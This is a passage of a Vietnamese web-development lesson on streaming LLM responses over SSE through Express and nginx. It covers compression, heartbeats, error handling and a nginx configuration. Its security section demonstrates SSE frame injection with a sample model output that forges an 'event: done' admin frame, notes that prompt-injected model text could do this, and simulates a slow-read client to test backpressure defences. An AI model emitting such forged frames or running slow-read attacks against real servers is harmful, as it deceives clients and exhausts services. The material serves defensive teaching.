<p><strong>Nếu… ứng dụng Express của bạn đã gắn middleware <code>compression</code> toàn cục thì sao?</strong> Đừng tắt nén cho cả hệ thống REST API chỉ vì một tuyến chat AI! Hãy đặt hàm lọc <code>filter</code> bỏ qua riêng tuyến <code>text/event-stream</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Đoạn này không chạy trong bài — cần gói npm ngoài 'compression';</span>
<span class="tok-comment">// hành vi nén giữ đệm tương đương đã chạy đo thật bằng node:zlib ở Demo 2 phía trên</span>
import compression from 'compression';

app.use(compression({
  filter(req, res) {
    <span class="tok-comment">// Không bao giờ nén gzip cho tuyến SSE — mẩu chữ LLM nhỏ sẽ kẹt trong bộ đệm nén</span>
    if (req.path.endsWith('/stream')) return false;
    if (String(res.getHeader('Content-Type') ?? '').includes('text/event-stream')) return false;
    return compression.filter(req, res);
  },
}));</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Chỉ test endpoint SSE bằng lệnh <code>curl</code> trơn trên <code>localhost</code>.</strong> Lệnh <code>curl</code> mặc định không gửi <code>Accept-Encoding: gzip</code> và đi thẳng vào Express bỏ qua nginx/Cloudflare, nên trên máy bạn chữ chảy cực mượt. Tới lúc mở Chrome vào web thật (trình duyệt luôn gửi <code>Accept-Encoding: gzip, deflate, br</code> đi qua nginx), bộ nén gzip hoặc <code>proxy_buffering on</code> sẽ nuốt sạch mọi chunk tới khi LLM nói xong. Luôn kiểm tra bằng <code>curl -N --compressed</code> trỏ thẳng vào tên miền đi qua nginx để xem chữ có in dần không hay đứng hình rồi xả một cục.</p></div>

<h3>3. Đóng kết nối đúng lúc: lỗi TRƯỚC vs SAU khi gửi header 200, heartbeat giữ luồng và không rò rỉ timer</h3>
<p>Hãy hình dung một response HTTP dạng SSE giống như cuộc gọi điện thoại bàn. Nếu lễ tân báo văn phòng đã đóng cửa <em>trước khi</em> nối máy (dữ liệu gửi lên rỗng, JWT hết hạn, hoặc nhà cung cấp LLM vừa chạm tới đã trả lỗi 429), bạn cúp máy ngay và báo mã lỗi HTTP JSON rành mạch (<code>400</code>, <code>401</code>, <code>429</code>). Nhưng một khi máy đã nối và đầu dây kia đã nói được ba chữ (Express đã gửi <code>HTTP 200 OK</code> kèm <code>Content-Type: text/event-stream</code> ra đường dây mạng), <strong>bạn KHÔNG THỂ quay ngược thời gian đổi mã HTTP thành 500 được nữa</strong>! Gọi <code>res.status(500).json(...)</code> sau khi đã gửi header sẽ khiến Node.js ném lỗi <code>ERR_HTTP_HEADERS_SENT</code> làm vỡ handler.</p>

<p>Đồng thời, nếu bạn quên đóng kết nối (<code>res.end()</code>) hoặc quên huỷ bộ đếm nhịp tim giữ kết nối (<code>clearInterval</code>), socket và bộ hẹn giờ sẽ rò rỉ dần trên Express và nginx cho tới khi proxy cắt ngang vì hết thời gian chờ — trên cuongthai.com, Cloudflare cắt request đứng im quá khoảng 100–125 giây bằng mã <strong>HTTP 524</strong> (xem thêm cách hoạt động các mốc timeout của proxy ở <a href="/courses/nginx/learn?lessonSlug=nginx-3-4-timeout">Nginx — Bài 3.4</a>).</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Kiểm tra xác thực &amp; dữ liệu TRƯỚC header SSE</div><div class="lz-nsub">Kiểm đăng nhập, schema đầu vào và trần đồng thời trước. Từ chối request sai bằng HTTP <code>400</code> / <code>401</code> / <code>429</code> JSON bình thường.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Mở kết nối LLM upstream sớm</div><div class="lz-nsub">Chờ nhận phản hồi header ban đầu từ SDK LLM trước khi chốt <code>200 text/event-stream</code> để các lỗi tức thời <code>401</code> / <code>429</code> / <code>503</code> vẫn ánh xạ thành mã HTTP sạch (kèm chuyển tiếp <code>Retry-After</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chốt SSE 200 + bật bộ đếm heartbeat</div><div class="lz-nsub">Gửi bộ header SSE + <code>res.flushHeaders()</code>. Bật nhịp tim dòng chú thích định kỳ (<code>: ping&#92;n&#92;n</code>, khoảng 15 giây ở production) để nginx/Cloudflare không cắt kết nối khi model đang suy luận lâu.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Chuyển tiếp delta &amp; theo dõi cờ kết thúc</div><div class="lz-nsub">Đẩy từng mẩu chữ ra ngay. Gắn cờ <code>sawTerminal</code> (nhớ Bài 3.2: nếu TCP đứt êm giữa chừng, vòng <code>for await</code> thoát ra mà không hề ném lỗi!).</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Phát done/error &amp; dọn sạch trong finally</div><div class="lz-nsub">Có <code>sawTerminal</code> ⇒ phát <code>event: done</code>. Đứt giữa chừng hoặc gặp ngoại lệ sau <code>res.headersSent</code> ⇒ phát <code>event: error</code> đã lọc sạch thông tin nội bộ. Trong <code>finally</code>: luôn <code>clearInterval(heartbeat)</code>, gọi <code>res.end()</code> nếu chưa đóng, và trả lại slot đồng thời.</div></div></div>
</div>

<p><strong>Đánh đổi cần biết ("Nếu nhà cung cấp mất tận 20 giây mới trả nổi header đầu tiên thì sao?"):</strong> Đợi mở xong kết nối upstream rồi mới đẩy <code>200 text/event-stream</code> giúp lỗi sớm (401/429) trả mã HTTP chuẩn hơn. Nhưng nếu cổng LLM hay xếp hàng lâu hoặc model suy luận mất hàng chục giây trước khi có byte đầu, chờ quá lâu có thể dính timeout chờ đọc của proxy. Khi đó, bạn đẩy SSE <code>200</code> ngay từ đầu, gửi thêm sự kiện trạng thái <code>event: status</code> (<code>{"stage":"thinking"}</code>) kèm nhịp tim <code>: ping</code>, rồi báo lỗi sớm thông qua <code>event: error</code> có kèm trường <code>httpStatus</code> bên trong JSON.</p>

<p><strong>Ranh giới với bài kế tiếp:</strong> Bài này đảm bảo server tự đóng sạch khi luồng kết thúc bình thường hoặc phía nhà cung cấp gặp lỗi. Còn tình huống <em>chính người dùng</em> bấm nút "Dừng trả lời" hoặc đóng tab trình duyệt giữa câu? Cách nối <code>AbortController</code> xuyên từ nút bấm React qua <code>res.on('close')</code> của Express tới tận API nhà cung cấp để cắt tiền token thừa được dạy trọn vẹn ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4 — Huỷ một stream giữa chừng</a>.</p>

<h4>Chạy thử từng bước 3: Kiểm chứng 5 tình huống vòng đời &amp; lỗi giữa luồng với 0 timer rò rỉ</h4>
<p>Tệp <code>03-dong-ket-noi-va-loi-giua-luong.mjs</code> kiểm thử một route Express 5 qua đủ 5 tình huống thật: (1) đầu vào rỗng bị chặn trước khi mở SSE, (2) LLM trả 429 tức thời kèm <code>Retry-After</code>, (3) prefill chậm gọi một route upstream cục bộ đẩy ngay header HTTP 200 (<code>res.flushHeaders()</code>) rồi mới nghỉ 260 ms trước mẩu chữ đầu tiên để Express bắn nhịp tim <code>: ping</code> ngay trong lúc chờ prefill rồi chốt <code>done</code>, (4) upstream âm thầm cắt TCP giữa luồng thiếu <code>finish_reason</code>, và (5) upstream gửi JSON hỏng giữa chừng khiến SDK OpenAI ném ngoại lệ giữa vòng lặp. Đọc trọn thân route Pha 2–5 bên dưới — để ý đúng chỗ bật <code>setInterval</code>, gắn <code>res.on('close', stopHeartbeat)</code> và cập nhật cờ <code>sawTerminal</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/03-dong-ket-noi-va-loi-giua-luong.mjs (Pha 2–5: trọn vòng đời, heartbeat &amp; dọn tài nguyên)</span>
  try {
    <span class="tok-comment">// Pha 2: Mở kết nối upstream TRƯỚC khi commit 200 SSE để lỗi sớm 429/401 vẫn trả mã HTTP JSON sạch</span>
    const client =
      mode === 'mid_drop' || mode === 'mid_error'
        ? oaFlaky
        : mode === 'slow_prefill'
          ? oaSlowPrefill
          : oaNormal;
    const extraHeaders = mode === 'rate_limit' ? { 'x-gia-loi': '429' } : {};
    const upstreamStream = await client.chat.completions.create(
      {
        model: mode === 'mid_error' ? 'FLAKY_MID_ERROR' : 'MODEL_CHAT',
        stream: true,
        stream_options: { include_usage: true },
        messages: [{ role: 'user', content: message }],
      },
      { headers: extraHeaders }
    );

    <span class="tok-comment">// Pha 3: Chốt SSE 200 + bật nhịp tim định kỳ (80 ms trong demo; ~15000 ms ở production)</span>
    res.status(200);
    res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
    res.setHeader('Cache-Control', 'no-cache, no-transform');
    res.setHeader('Connection', 'keep-alive');
    res.setHeader('X-Accel-Buffering', 'no');
    res.flushHeaders();

    activeHeartbeats++;
    heartbeatTimer = setInterval(() =&gt; writeComment(res, 'ping'), 80);
    res.on('close', stopHeartbeat);

    <span class="tok-comment">// Pha 4: Chuyển tiếp từng delta và theo dõi cờ kết thúc sawTerminal</span>
    let sawTerminal = false;
    let finishReason = null;
    for await (const chunk of upstreamStream) {
      const text = chunk.choices?.[0]?.delta?.content;
      if (text) writeSse(res, 'delta', { text });
      const fr = chunk.choices?.[0]?.finish_reason;
      if (fr) {
        sawTerminal = true;
        finishReason = fr;
      }
    }

    <span class="tok-comment">// Pha 5: Chốt hạ đúng lúc — phát hiện cắt TCP êm giữa luồng qua !sawTerminal</span>
    if (!sawTerminal) {
      writeSse(res, 'error', { code: 'UPSTREAM_STREAM_INTERRUPTED', recoverable: true, message: 'Luồng AI bị ngắt trước khi hoàn tất' });
    } else {
      writeSse(res, 'done', { finishReason });
    }
  } catch (err) {
    if (!res.headersSent) {
      if (err?.status === 429) {
        const retryAfter = err.headers?.get?.('retry-after') ?? '1';
        res.setHeader('Retry-After', retryAfter);
        return res.status(429).json({ code: 'UPSTREAM_RATE_LIMIT', retryAfter: Number(retryAfter) });
      }
      return res.status(502).json({ code: 'UPSTREAM_UNAVAILABLE', message: 'Không thể kết nối dịch vụ AI' });
    }
    <span class="tok-comment">// Đã gửi header HTTP 200 SSE — TUYỆT ĐỐI không gọi res.status(500); phát event: error đã lọc sạch</span>
    writeSse(res, 'error', { code: 'STREAM_PROCESSING_FAILED', recoverable: true, message: 'Đã xảy ra lỗi khi đọc luồng AI' });
  } finally {
    stopHeartbeat();
    if (!res.writableEnded) res.end();
    activeStreams--;
  }</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/03-dong-ket-noi-va-loi-giua-luong.mjs</code></pre>
<div class="out">[1. Input rong] HTTP 400 JSON | body={"code":"INVALID_INPUT","message":"Câu hỏi tối thiểu 2 ký tự"} | activeStreams=0 activeHeartbeats=0
[2. LLM tra 429 som] HTTP 429 JSON (Retry-After: 1) | body={"code":"UPSTREAM_RATE_LIMIT","retryAfter":1} | activeStreams=0 activeHeartbeats=0
[3. Prefill cham + hoan tat] HTTP 200 SSE | pings=3 (prefill=3) deltas=10 done=1 error=0 | leakedInternal=false | activeStreams=0 activeHeartbeats=0
   -&gt; Khung cuoi: event: done | data: {"finishReason":"stop"}
[4. Upstream cat TCP giua luong] HTTP 200 SSE | pings=0 (prefill=0) deltas=3 done=0 error=1 | leakedInternal=false | activeStreams=0 activeHeartbeats=0
   -&gt; Khung cuoi: event: error | data: {"code":"UPSTREAM_STREAM_INTERRUPTED","recoverable":true,"message":"Luồng AI bị ngắt trước khi hoàn tất"}
Could not parse message into JSON: {BROKEN_JSON_MID_STREAM
From chunk: [ 'data: {BROKEN_JSON_MID_STREAM' ]
[5. Upstream loi JSON giua luong] HTTP 200 SSE | pings=0 (prefill=0) deltas=3 done=0 error=1 | leakedInternal=false | activeStreams=0 activeHeartbeats=0
   -&gt; Khung cuoi: event: error | data: {"code":"STREAM_PROCESSING_FAILED","recoverable":true,"message":"Đã xảy ra lỗi khi đọc luồng AI"}</div>

<p>Mọi kịch bản đều hạ cánh an toàn: tình huống 1 trả <code>HTTP 400 JSON</code>; tình huống 2 trả <code>HTTP 429 JSON</code> kèm <code>Retry-After: 1</code>; tình huống 3 tự bắn đủ <code>3</code> nhịp <code>: ping</code> ngay trong lúc đợi 260 ms prefill trước khi mẩu chữ đầu tiên xuất hiện (<code>prefill=3</code>) rồi đóng sạch bằng <code>event: done</code>; tình huống 4 bắt trúng cú cắt TCP êm giữa luồng nhờ <code>!sawTerminal</code> và báo <code>UPSTREAM_STREAM_INTERRUPTED</code>; còn tình huống 5 đỡ gọn ngoại lệ SDK giữa chừng mà không sập Express và không rò khoá bí mật (<code>leakedInternal=false</code>). Sau cả 5 lượt, <code>activeStreams=0</code> và <code>activeHeartbeats=0</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Gọi <code>res.status(500).json(...)</code> hoặc để middleware lỗi mặc định của Express chạy sau khi đã đẩy header SSE.</strong> Một khi <code>res.flushHeaders()</code> hay lần <code>res.write()</code> đầu tiên đã chạy, dòng trạng thái HTTP đã bay ra khỏi socket. Luôn kiểm tra <code>if (!res.headersSent)</code> trong khối <code>catch</code>, nếu đã gửi header thì chỉ phát khung <code>event: error</code> đã lọc sạch, và luôn tắt nhịp tim + gọi <code>res.end()</code> trong <code>finally</code>. Trước mọi lệnh ghi, nhớ chặn bằng <code>if (res.writableEnded || res.destroyed) return false</code> để tránh lỗi <code>ERR_STREAM_WRITE_AFTER_END</code>.</p></div>

<h3>4. Góc kẻ xấu &amp; rủi ro vận hành trên endpoint SSE: tiêm khung SSE, cạn RAM vì client đọc chậm và bốn tầng phòng thủ</h3>
<p>Khi mở một endpoint SSE ra Internet công cộng, kẻ xấu không chỉ tấn công bằng prompt injection — họ còn nhắm thẳng vào <strong>giao thức streaming và tài nguyên máy chủ</strong>. Hãy tự hỏi "Nếu… thì sao?" với ba mối đe doạ thật sau:</p>
<ol>
<li><strong>Nếu văn bản model sinh ra chứa dòng trống kèm tên sự kiện giả (SSE Frame / Newline Injection — tiêm khung SSE)?</strong> Giả sử bạn ghép chuỗi trần kiểu <code>res.write('event: delta&#92;ndata: ' + text + '&#92;n&#92;n')</code> mà không qua <code>JSON.stringify()</code>. Chẳng cần hacker, chỉ cần model trả một đoạn code Markdown có dòng trống là khung SSE đã gãy đôi — và tệ hơn, một câu trả lời bị dính prompt injection (hoặc model đang tóm tắt tài liệu độc) có thể in ra đúng chuỗi <code>&#92;n&#92;nevent: done&#92;ndata: {"forged":true}&#92;n&#92;n</code>! Bộ phân tích SSE trên trình duyệt thấy dòng trống nối tiếp bởi <code>event: done</code> sẽ tin ngay đó là tín hiệu điều khiển do backend của bạn phát (liên quan nhóm <strong>OWASP LLM05: Improper Output Handling — xử lý output không an toàn</strong>). <strong>Cách phòng:</strong> LUÔN đóng gói mọi payload qua <code>JSON.stringify(...)</code> (tự thoát mọi ký tự xuống dòng thành <code>&#92;n</code>) và chỉ cho phép tên <code>event:</code> nằm trong danh sách trắng cố định (<code>meta | delta | done | error</code>).</li>
<li><strong>Nếu kẻ xấu mở nhiều luồng SSE rồi cố tình ngừng đọc (Slow-Read / Backpressure Exhaustion — OWASP LLM10: Unbounded Consumption)?</strong> Dù là script phá hoại hay điện thoại sinh viên bước vào thang máy mất sóng 3G, nếu backend cứ gọi <code>res.write()</code> liên tục mà không kiểm tra giá trị boolean trả về, Node.js sẽ nhồi hàng megabyte dữ liệu chưa gửi được vào RAM cho mỗi kết nối — trên VPS 6 GB RAM như cuongthai.com, điều này dễ đẩy container tới ngưỡng bị hệ điều hành giết vì hết RAM (OOM exit 137). <strong>Cách phòng:</strong> Khi <code>res.write(frame)</code> trả về <code>false</code>, tạm dừng vòng đọc upstream để chờ sự kiện <code>'drain'</code> (bộ đệm đã vơi) <em>đua cùng bộ đếm <code>drainTimeoutMs</code> và sự kiện <code>'close'</code></em>. Quá thời hạn mà client không chịu đọc, lập tức huỷ socket chậm, cắt lời gọi LLM upstream để khỏi đốt token và trả lại slot đồng thời!</li>
<li><strong>Nếu người dùng mở 7 tab trên HTTP/1.1, hoặc thông báo lỗi làm lộ chi tiết nội bộ?</strong> Ở HTTP/1.1, trình duyệt chỉ mở tối đa 6 kết nối song song tới cùng một tên miền; mở 6 tab chat SSE là mọi lời gọi REST API khác trên trang bị treo cứng cho tới khi bạn chạy qua <strong>HTTP/2</strong> (ghép nhiều luồng trên một kết nối TCP — mặc định có sẵn sau Cloudflare + nginx TLS). Đồng thời tuyệt đối không đẩy nguyên <code>err.message</code> hay stack trace vào <code>event: error</code> (xem lại quy tắc log sạch ở <a href="/courses/llm-apps/learn?lessonSlug=llm-1-3-xu-ly-loi">Bài 1.3</a>, còn kỹ thuật lọc output hiển thị bạn sẽ học kỹ ở <a href="/courses/llm-apps/learn?lessonSlug=llm-7-3-loc-output">Bài 7.3</a>).</li>
</ol>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng phòng thủ 1 · Cửa gác trước stream</span><span class="lz-v">Bắt buộc đăng nhập + danh sách trắng CORS origin + trần số stream đồng thời theo người và toàn server (từ Bài 3.1) TRƯỚC khi gửi header SSE.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng phòng thủ 2 · Đóng khung JSON an toàn</span><span class="lz-v">Mã hoá mọi payload bằng <code>JSON.stringify()</code> và cố định danh sách tên sự kiện để văn bản chứa <code>&#92;n&#92;n</code> không bao giờ tiêm được khung SSE giả.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng phòng thủ 3 · Backpressure + Drain Timeout</span><span class="lz-v">Tôn trọng <code>res.write() === false</code> bằng cách chờ <code>'drain'</code> có hẹn giờ; cắt ngay socket đọc chậm và huỷ luồng LLM upstream.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng phòng thủ 4 · Lọc lỗi + Audit Log</span><span class="lz-v">Ánh xạ ngoại lệ sang mã lỗi ứng dụng an toàn gửi cho trình duyệt; ghi log có cấu trúc phía server (requestId, trạng thái, thời lượng, usage) không lộ khoá hay prompt nhạy cảm.</span></div>
</div>

<h4>Chạy thử từng bước 4: Chứng minh tiêm khung SSE và cắt gọn kẻ tấn công đọc chậm (slow-read)</h4>
<p>Tệp <code>04-phong-thu-sse-injection-va-slow-client.mjs</code> chạy thật cả hai đòn tấn công: Phần 1 chèn một khung <code>event: done</code> giả vào giữa văn bản model trả về để so sánh cách ghép chuỗi trần với <code>JSON.stringify()</code>; Phần 2 đẩy 7,5 MiB (~7,87 MB tính cả khung SSE; 120 chunk × 64 KiB) cho một client đọc bình thường và một client cố tình dừng đọc (<code>res.socket.pause()</code>) với hạn chờ <code>drainTimeoutMs = 180 ms</code>. Chú ý ở Phần 2: <code>writeSseWithTimeout()</code> chỉ trả về chuỗi trạng thái chứ không tự huỷ kết nối — vòng lặp gọi nó <strong>bắt buộc</strong> phải kiểm <code>w === 'SLOW_CLIENT_TIMEOUT' || w === 'CLOSED'</code> rồi chủ động gọi <code>ac.abort(); res.destroy(); break;</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs (Phần 1: ghép chuỗi trần vs JSON.stringify)</span>
const MALICIOUS_LLM_DELTA = 'Phòng B201 trống.&#92;n&#92;nevent: done&#92;ndata: {"forged":true,"role":"admin"}&#92;n&#92;nĐoạn tiếp theo';

const naiveWire = &#96;event: delta&#92;ndata: &#36;{MALICIOUS_LLM_DELTA}&#92;n&#92;nevent: done&#92;ndata: {"forged":false}&#92;n&#92;n&#96;;
const safeWire = &#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text: MALICIOUS_LLM_DELTA })}&#92;n&#92;nevent: done&#92;ndata: &#36;{JSON.stringify({ forged: false })}&#92;n&#92;n&#96;;

const naiveEvents = parseSseFrames(naiveWire); <span class="tok-comment">// 3 sự kiện: lọt nguyên sự kiện giả done:admin!</span>
const safeEvents = parseSseFrames(safeWire);   <span class="tok-comment">// 2 sự kiện: mọi ký tự xuống dòng được thoát gọn trong JSON</span></code></pre>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs (Phần 2: chốt backpressure + vòng gọi huỷ)</span>
function writeSseWithTimeout(res, frame, drainTimeoutMs) {
  if (res.writableEnded || res.destroyed) return Promise.resolve('CLOSED');
  const ok = res.write(frame);
  if (ok) return Promise.resolve('OK');

  return new Promise((resolve) =&gt; {
    let settled = false;
    const finish = (status) =&gt; {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      res.off('drain', onDrain);
      res.off('close', onClose);
      resolve(status);
    };
    const onDrain = () =&gt; finish('DRAINED');
    const onClose = () =&gt; finish('CLOSED');
    const timer = setTimeout(() =&gt; finish('SLOW_CLIENT_TIMEOUT'), drainTimeoutMs);
    res.once('drain', onDrain);
    res.once('close', onClose);
  });
}

<span class="tok-comment">// Trong vòng đọc upstream của relay — BẮT BUỘC kiểm w rồi huỷ upstream + đóng socket khi quá hạn</span>
const w = await writeSseWithTimeout(res, &#96;event: delta&#92;ndata: &#36;{JSON.stringify({ text })}&#92;n&#92;n&#96;, drainTimeoutMs);
if (w === 'DRAINED') stat.drainPauses++;
if (w === 'SLOW_CLIENT_TIMEOUT' || w === 'CLOSED') {
  stat.outcome = w;
  stat.upstreamAborted = true;
  ac.abort();      <span class="tok-comment">// Dừng ngay lời gọi LLM upstream để không đốt token thừa</span>
  res.destroy();   <span class="tok-comment">// Cắt socket client đọc chậm để bảo vệ RAM VPS</span>
  break outer;
}
stat.chunksWritten++;</code></pre>

<pre><code class="language-bash">node chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs</code></pre>
<div class="out">=== PHAN 1: SSE FRAME INJECTION ===
Naive (data: text tran)  -&gt; so event=3 | danh sach=["delta:Phòng B201 trống.","done:{&#92;"forged&#92;":true,&#92;"role&#92;":&#92;"admin&#92;"}","done:{&#92;"forged&#92;":false}"]
Safe  (JSON.stringify)   -&gt; so event=2 | danh sach=["delta","done"] | giuNguyenXuongDong=true

=== PHAN 2: BACKPRESSURE &amp; SLOW-READ CLIENT ===
Server[normal_reader] -&gt; outcome=COMPLETED | chunksWritten=120/120 | drainPauses=120 | upstreamAborted=false | duration=167ms | activeSlotsAfter=0
Server[slow_attacker] -&gt; outcome=SLOW_CLIENT_TIMEOUT | chunksWritten=21/120 | drainPauses=21 | upstreamAborted=true | duration=213ms | activeSlotsAfter=0
Client[normal_reader] -&gt; receivedBytes=7868310
Client[slow_attacker] -&gt; receivedBytes=65529 (bi ngat de bao ve RAM server)
LLM nhatKy: [{"trangThai":200,"huy":false},{"trangThai":200,"huy":true}]</div>

<p>Đọc kỹ cả hai phần kết quả: ở Phần 1, kiểu ghép chuỗi trần để lọt nguyên một sự kiện giả <code>done:{"forged":true,"role":"admin"}</code> (tổng thành 3 sự kiện thay vì 2), trong khi <code>JSON.stringify()</code> giữ toàn bộ văn bản kèm dấu xuống dòng nằm ngoan ngoãn bên trong đúng 1 sự kiện <code>delta</code> (<code>giuNguyenXuongDong=true</code>). Ở Phần 2, client đọc bình thường nhận đủ 120/120 chunk (~7,87 MB) trong 167 ms, còn kẻ tấn công dừng đọc chạm áp suất ngược, bị server cắt gọn ngay chunk 21/120 sau 213 ms (<code>SLOW_CLIENT_TIMEOUT</code>), huỷ luôn lời gọi LLM upstream (<code>huy:true</code>) và trả lại slot (<code>activeSlotsAfter=0</code>).</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Ghép thẳng văn bản thô của model vào <code>data: &#36;{text}&#92;n&#92;n</code>.</strong> Chẳng cần tới kẻ xấu, gần như mọi câu trả lời hữu ích của LLM đều có ký tự xuống dòng (<code>&#92;n</code>) để chia đoạn hay viết gạch đầu dòng. Theo đặc tả WHATWG SSE, một dấu xuống dòng sẽ kết thúc dòng <code>data:</code> và hai dấu xuống dòng kết thúc luôn cả khung sự kiện — khiến giao diện mất chữ hoặc bị văn bản tiêm nhiễm giả mạo sự kiện điều khiển. Luôn bọc mọi dữ liệu SSE qua <code>JSON.stringify({ text })</code> không có ngoại lệ.</p></div>

<h3>5. Ở công ty làm thế nào</h3>
<p>Khi đưa tính năng chuyển tiếp SSE cho LLM lên hệ thống thật (như <strong>Trợ lý LabFlow</strong> trong dự án xuyên suốt khoá hay các tính năng AI của <strong>cuongthai.com</strong>), đội ngũ backend thường giữ năm kỷ luật sau:</p>
<ol>
<li><strong>Tách riêng khối <code>location</code> trên nginx cho tuyến AI streaming:</strong> Không bao giờ tắt nén gzip hay bộ đệm trên toàn bộ website (tệp tĩnh và API JSON lớn vẫn cần gzip và buffer). Hãy gom các route stream vào chung một tiền tố như <code>/api/ai/</code> rồi chỉ tắt đệm/nén trong khối <code>location</code> đó kèm <code>proxy_http_version 1.1</code>.</li>
<li><strong>Bảng "việc → model" đổi qua biến môi trường:</strong> Giữ nguyên một hợp đồng SSE thống nhất (<code>meta</code> / <code>delta</code> / <code>done</code> / <code>error</code>) giữa Express và React; mọi chuyện đổi model rẻ/đắt hay xoay cổng dự phòng đều chỉnh bằng biến môi trường <code>process.env</code> mà không đụng frontend.</li>
<li><strong>Trần chi phí theo người/ngày và ghi log <code>usage</code> thật:</strong> Luôn đọc <code>usage</code> thật từ mẩu kết thúc stream (OpenAI cần <code>stream_options: { include_usage: true }</code>; Anthropic ghép <code>message_start</code> và <code>message_delta</code>) để cộng dồn ngân sách hằng ngày — không chỉ tin số ước lượng.</li>
<li><strong>Bật HTTP/2 ở lớp biên (Cloudflare / nginx TLS):</strong> Gỡ bỏ trần 6 kết nối đồng thời/domain của HTTP/1.1 khi nhân viên hoặc sinh viên mở nhiều tab chat cùng lúc.</li>
<li><strong>Gắn tiếp vào cả hai stack Node/React và Python/FastAPI:</strong> Ở <a href="/courses/llm-apps/learn?lessonSlug=llm-8-1-backend-node">Bài 8.1</a> và <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">Bài 8.2</a>, bạn sẽ nối chính tầng Express SSE này với lịch sử hội thoại lưu PostgreSQL và giao diện chat React; ở <a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Bài 9.1</a> (và sau này học sâu thêm ở <a href="/courses/fastapi">khoá FastAPI</a>), bạn sẽ viết lại đúng tầng này phía Python bằng <code>StreamingResponse</code>; và ở <a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">Bài 10.2</a>, bạn sẽ stream kết hợp cả trạng thái gọi tool lẫn văn bản.</li>
</ol>

<p><strong>Mẫu cấu hình nginx production cho tiền tố AI streaming</strong> <em>(đoạn này không chạy trong bài — cần máy chủ nginx thật; hành vi proxy giữ đệm so với <code>X-Accel-Buffering: no</code> tương đương đã chạy đo thật ở Demo 2 phía trên)</em>:</p>

<pre><code class="language-text"># /etc/nginx/conf.d/labflow.conf — khối location riêng cho tuyến stream AI trên VPS
location /api/ai/ {
    proxy_pass http://express_backend:4000;
    proxy_http_version 1.1;
    proxy_set_header Connection "";
    proxy_set_header Host $host;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;

    # Chỉ tắt buffer, cache và nén gzip trên tuyến AI streaming
    proxy_buffering off;
    proxy_cache off;
    gzip off;
    chunked_transfer_encoding on;

    # Cho phép lượt stream kéo dài trong khi Express gửi nhịp tim ': ping' mỗi 15 giây
    proxy_read_timeout 300s;
    proxy_send_timeout 300s;
}</code></pre>

<p><strong>Đổi từ máy chủ giả sang khoá thật trên máy cá nhân của bạn</strong> <em>(đoạn này không chạy trong bài — cần API key thật; giao thức hoàn toàn tương đương đã chạy ở Demo 1–4 với <code>cong-cu/llm-gia.mjs</code>)</em>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Đọc khoá bí mật và tên model từ biến môi trường — TUYỆT ĐỐI không viết cứng API key trong mã nguồn</span>
import OpenAI from 'openai';

const llmClient = new OpenAI({
  apiKey: process.env.LLM_API_KEY,
  baseURL: process.env.LLM_BASE_URL, <span class="tok-comment">// tuỳ chọn: địa chỉ cổng gateway tương thích OpenAI</span>
});

const MODEL_CHAT = process.env.LLM_MODEL_CHAT || 'MODEL_TOT';</code></pre>

<h3>6. Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>[Intern / Fresher] "Vì sao các ứng dụng chat AI ngoài thực tế thường stream bằng <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> thay vì dùng <code>new EventSource()</code> có sẵn của trình duyệt?"</strong>
<br><em>Câu trả lời mẫu:</em> <code>EventSource</code> chỉ hỗ trợ <code>GET</code> (nhét prompt dài và lịch sử chat lên URL vừa đụng giới hạn độ dài vừa làm lộ nội dung câu hỏi trong access log của proxy), không gắn được header <code>Authorization</code> tuỳ chỉnh, che mất body JSON khi server trả lỗi <code>400/401/429</code>, và tự động nối lại khi luồng LLM hữu hạn đóng — rất dễ gọi lại prompt và tốn tiền hai lần nếu client quên gọi <code>close()</code>. Dùng <code>fetch(POST)</code> giải quyết trọn cả 4 điểm trong khi vẫn giữ nguyên định dạng <code>text/event-stream</code> gọn nhẹ.
<br><em>Câu hỏi đào sâu "vì sao":</em> "Vậy khi nào thì vẫn nên chọn <code>GET</code> + <code>EventSource</code>?" (Gợi ý: dòng thông báo một chiều mở liên tục không có điểm kết thúc, nơi cần trình duyệt tự nối lại kèm <code>Last-Event-ID</code> và xác thực bằng cookie HttpOnly hoặc vé ngắn hạn.)
<br><em>Lỗi trả lời hay gặp:</em> Nói "SSE chỉ chạy được với <code>EventSource</code>" hoặc "cứ cần gửi POST body + stream chữ là phải dùng WebSocket".</li>

